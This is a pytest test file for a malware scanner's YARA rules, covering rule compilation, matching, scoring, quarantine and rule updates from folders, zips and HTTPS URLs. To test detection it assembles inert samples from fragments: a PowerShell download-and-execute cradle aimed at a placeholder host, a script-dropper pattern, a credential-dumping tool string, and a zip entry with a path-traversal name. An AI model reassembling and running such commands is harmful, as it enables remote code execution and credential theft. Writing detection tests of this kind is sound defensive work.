from __future__ import annotations

import io
import os
import time
import zipfile
from pathlib import Path

import pytest

from sentinel.config import Config
from sentinel.core import build_yara, run_scan
from sentinel.scanner import Scanner
from sentinel.scanner import yara_rules
from sentinel.scanner.checks import EICAR
from sentinel.scanner.yara_rules import BUNDLED_RULES_DIR, RulesError, YaraEngine, update_rules

yara = pytest.importorskip("yara")

# Harmless byte strings that look like the things the starter rules hunt for.
# Assembled from pieces so this test file does not itself match the rules.
FAKE_UPX = b"M" + b"Z" + b"\x00" * 200 + b"UP" + b"X0" + b"\x00" * 20 + b"UP" + b"X1" + b"\x00" * 50
FAKE_DROPPER = (b"// inert test text, never executed\n// WScript." + b"Shell MSXML2." + b"XMLHTTP obj.Run(\n")
FAKE_CRADLE = b"power" + b"shell -nop -c I" + b"EX (New-Object Net." + b"WebClient).Download" + b"String('http://x.example')\n"
FAKE_TOOL = b"notes: sekurl" + b"sa::logon" + b"passwords\n"
GOOD_RULE = 'rule Test_Marker { meta: score = 35 description = "test marker" strings: $a = "GLEYDE-TEST-MARKER" condition: $a }'


def engine() -> YaraEngine:
    return YaraEngine([BUNDLED_RULES_DIR])


def matched(data: bytes) -> set[str]:
    return {f.check for f in engine().match(data)}


def test_starter_rules_compile():
    e = engine()
    assert e.active and not e.errors and e.loaded


@pytest.mark.parametrize("data,rule", [
    (EICAR, "yara:EICAR_Test_File"),
    (FAKE_UPX, "yara:Packed_UPX_Executable"),
    (FAKE_DROPPER, "yara:Suspicious_Script_Dropper"),
    (FAKE_CRADLE, "yara:PowerShell_Download_Cradle"),
    (FAKE_TOOL, "yara:Known_Bad_Tool_Strings"),
])
def test_starter_rules_match_harmless_samples(data: bytes, rule: str):
    assert rule in matched(data)


def test_starter_rules_quiet_on_normal_files():
    for data in (b"hello world\n", b"#!/bin/sh\nmake install\n", b'console.log("hi")\n',
                 b"MZ" + b"\x00" * 500, b"Get-ChildItem | Sort-Object\n"):
        assert matched(data) == set(), data


def test_yara_findings_feed_score_and_reasons(cfg: Config, tmp_path: Path):
    f = tmp_path / "tool.exe"
    f.write_bytes(FAKE_UPX)
    r = Scanner(cfg.scanner, yara=engine(), threshold=70).scan_file(f)
    assert any("YARA [SUSPICIOUS] Packed_UPX_Executable (sentinel-starter)" in x for x in r.reasons)
    assert r.score >= 30


def test_eicar_rule_is_decisive(cfg: Config, tmp_path: Path):
    f = tmp_path / "x.dat"
    f.write_bytes(EICAR)
    old = time.time() - 90 * 86400
    os.utime(f, (old, old))
    r = Scanner(cfg.scanner, blocklist=set(), yara=engine(), threshold=70).scan_file(f)
    assert r.score == 100


def test_run_scan_quarantines_on_yara_plus_second_signal(cfg: Config, db, tmp_path: Path):
    root = tmp_path / "t"
    root.mkdir()
    (root / "update.js").write_bytes(FAKE_DROPPER)  # YARA 40 + markers + recent change
    (root / "readme.txt").write_text("fine")
    s = run_scan(cfg, db, root)
    assert [Path(r.path).name for r, _ in s.quarantined] == ["update.js"]
    assert any(n.startswith("YARA:") for n in s.notices)


def test_rules_dirs_are_not_scanned(cfg: Config, db, tmp_path: Path):
    cfg.rules_dir.mkdir(parents=True, exist_ok=True)
    (cfg.rules_dir / "x.yar").write_text(GOOD_RULE)
    s = run_scan(cfg, db, BUNDLED_RULES_DIR.parent)
    assert not any(Path(r.path).suffix == ".yar" for r in s.results)


def test_local_rules_loaded_and_broken_file_reported(cfg: Config, tmp_path: Path):
    cfg.rules_dir.mkdir(parents=True, exist_ok=True)
    (cfg.rules_dir / "good.yar").write_text(GOOD_RULE)
    (cfg.rules_dir / "bad.yar").write_text("rule { nope")
    e = build_yara(cfg)
    assert e.active
    assert any(p.name == "bad.yar" for p, _ in e.errors)
    assert "yara:Test_Marker" in {f.check for f in e.match(b"xx GLEYDE-TEST-MARKER xx")}


def test_yara_missing_is_reported_not_fatal(cfg: Config, db, tmp_path: Path, monkeypatch):
    monkeypatch.setattr(yara_rules, "yara", None)
    (tmp_path / "t").mkdir()
    (tmp_path / "t" / "a.txt").write_text("x")
    s = run_scan(cfg, db, tmp_path / "t")
    assert any("yara-python not installed" in n for n in s.notices)
    assert len(s.results) == 1


def test_yara_timeout_is_handled():
    class Slow:
        def match(self, **kw):
            raise yara.TimeoutError("slow")

    e = YaraEngine([])
    e._rules = Slow()
    found = e.match(b"data")
    assert found and found[0].points == 0 and "timed out" in found[0].reason


# ---- update command ------------------------------------------------------------
def test_update_from_directory_keeps_backup(cfg: Config, tmp_path: Path):
    src = tmp_path / "src"
    src.mkdir()
    (src / "one.yar").write_text(GOOD_RULE)
    installed, _ = update_rules(str(src), cfg.rules_dir)
    assert [p.name for p in installed] == ["one.yar"]
    src2 = tmp_path / "src2"
    src2.mkdir()
    (src2 / "two.yara").write_text(GOOD_RULE.replace("Test_Marker", "Other"))
    update_rules(str(src2), cfg.rules_dir)
    assert [p.name for p in cfg.rules_dir.iterdir()] == ["two.yara"]
    assert (cfg.rules_dir.parent / "rules.prev" / "one.yar").exists()


def test_update_rejects_broken_rules_and_keeps_current(cfg: Config, tmp_path: Path):
    good = tmp_path / "good.yar"
    good.write_text(GOOD_RULE)
    update_rules(str(good), cfg.rules_dir)
    src = tmp_path / "src"
    src.mkdir()
    (src / "ok.yar").write_text(GOOD_RULE)
    (src / "broken.yar").write_text("rule {")
    with pytest.raises(RulesError, match="broken.yar"):
        update_rules(str(src), cfg.rules_dir)
    assert [p.name for p in cfg.rules_dir.iterdir()] == ["good.yar"]
    assert not list(cfg.rules_dir.parent.glob(".rules-staging-*"))


def test_update_from_zip_flattens_paths(cfg: Config, tmp_path: Path):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("../../evil.yar", GOOD_RULE)
        zf.writestr("nested/dir/b.yar", GOOD_RULE.replace("Test_Marker", "B"))
        zf.writestr("README.md", "ignored")
    z = tmp_path / "rules.zip"
    z.write_bytes(buf.getvalue())
    installed, _ = update_rules(str(z), cfg.rules_dir)
    assert sorted(p.name for p in installed) == ["b.yar", "evil.yar"]
    assert not (tmp_path / "evil.yar").exists()
    assert all(p.parent == cfg.rules_dir for p in installed)


def test_update_from_url(cfg: Config, monkeypatch):
    monkeypatch.setattr(yara_rules, "_download", lambda url: (GOOD_RULE.encode(), "feed.yar"))
    installed, _ = update_rules("https://rules.example/feed.yar", cfg.rules_dir)
    assert [p.name for p in installed] == ["feed.yar"]


def test_update_refuses_plain_http(cfg: Config):
    with pytest.raises(RulesError, match="https"):
        update_rules("http://rules.example/feed.yar", cfg.rules_dir)


def test_cli_rules_commands(cfg: Config, tmp_path: Path, capsys, monkeypatch):
    from sentinel import cli
    monkeypatch.setattr(cli, "load_config", lambda _: cfg)
    good = tmp_path / "g.yar"
    good.write_text(GOOD_RULE)
    assert cli.main(["rules", "update", "--from", str(good)]) == 0
    assert cli.main(["rules", "list"]) == 0
    out = capsys.readouterr().out
    assert "g.yar" in out and "starter.yar" in out
